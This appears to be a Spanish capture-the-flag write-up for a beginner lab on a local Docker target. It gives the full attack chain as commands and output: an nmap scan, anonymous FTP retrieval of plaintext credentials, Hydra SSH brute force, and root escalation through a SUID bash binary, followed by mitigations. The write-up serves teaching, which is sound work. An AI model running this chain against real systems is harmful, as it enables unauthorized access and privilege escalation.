# 🔐 Writeup — Lab: Transferencia
> **Plataforma:** [WHOAMI-LABS.COM](https://www.whoami-labs.com)
> **Dificultad:** Principiante
> **Fecha:** 10 de Abril de 2026
> **Autor:** Rodrigo-hckr

---

## 📋 Índice
1. [Descripción](#descripción)
2. [Reconocimiento](#1-reconocimiento)
3. [Enumeración](#2-enumeración)
4. [Explotación](#3-explotación)
5. [Escalada de Privilegios](#4-escalada-de-privilegios)
6. [Flag](#5-flag)
7. [Conclusión](#6-conclusión)

---

## Descripción

Laboratorio enfocado en transferencia insegura de credenciales, enumeración FTP y escalada de privilegios mediante binarios SUID.

| Campo | Detalle |
|-------|---------|
| **IP objetivo** | 172.17.0.2 |
| **SO detectado** | Debian GNU/Linux |
| **Entorno** | Docker (local) |
| **Vector inicial** | FTP Anónimo |
| **Escalada** | SUID /usr/bin/bash |

---

## 1. Reconocimiento

### 1.1 Escaneo Nmap

\`\`\`bash
nmap -sV -sC -p- --open -T4 172.17.0.2 -oN nmap/initial_scan.txt
\`\`\`

### 1.2 Resultados

\`\`\`
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    1 65534    65534        4096 Nov 27 03:15 pub
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7 (protocol 2.0)
80/tcp open  http    nginx
|_http-title: Transferencia
\`\`\`

| Puerto | Servicio | Versión | Observación |
|--------|----------|---------|-------------|
| 21/tcp | FTP | vsftpd 3.0.5 | ⚠️ Login anónimo habilitado |
| 22/tcp | SSH | OpenSSH 10.0p2 Debian 7 | Acceso remoto |
| 80/tcp | HTTP | nginx | Página web |

---

## 2. Enumeración

### 2.1 FTP Anónimo

\`\`\`bash
ftp 172.17.0.2
# Name: anonymous
# Password: (vacío)
ftp> cd pub
ftp> get usuarios.txt
\`\`\`

### 2.2 Contenido de usuarios.txt

\`\`\`
carlos:qwerty
maria:123456
guest:guest
admin:admin
test:user123
alberto:admin123
\`\`\`

> Credenciales en texto plano expuestas vía FTP anónimo.

---

## 3. Explotación

### 3.1 Fuerza bruta SSH con Hydra

\`\`\`bash
hydra -C evidencias/usuarios.txt ssh://172.17.0.2 -t 4 -V
\`\`\`

### 3.2 Credencial válida

\`\`\`
[22][ssh] host: 172.17.0.2   login: alberto   password: admin123
\`\`\`

### 3.3 Acceso SSH

\`\`\`bash
ssh alberto@172.17.0.2
# password: admin123
\`\`\`

---

## 4. Escalada de Privilegios

### 4.1 Búsqueda SUID

\`\`\`bash
find / -perm -4000 -type f 2>/dev/null
\`\`\`

### 4.2 Explotación

\`\`\`bash
/usr/bin/bash -p
bash-5.2# id
uid=1000(alberto) euid=0(root)
\`\`\`

---

## 5. Flag

\`\`\`bash
cat /root/flag.txt
@n0n_h@****
\`\`\`

---

## 6. Conclusión

### Cadena de ataque

\`\`\`
FTP Anónimo → usuarios.txt → Hydra SSH → alberto:admin123 → SUID bash → root → flag
\`\`\`

### Vulnerabilidades

| # | Vulnerabilidad | Severidad | Mitigación |
|---|---------------|-----------|------------|
| 1 | FTP anónimo habilitado | 🟡 Media | Deshabilitar en vsftpd.conf |
| 2 | Credenciales en texto plano | 🔴 Alta | Usar SFTP/FTPS |
| 3 | Contraseñas débiles | 🔴 Alta | Política de contraseñas robusta |
| 4 | SUID en /usr/bin/bash | 🔴 Crítica | Auditar binarios SUID periódicamente |

---
*Writeup educativo — WHOAMI-LABS.COM | Rodrigo-hckr*
ENDOFFILE
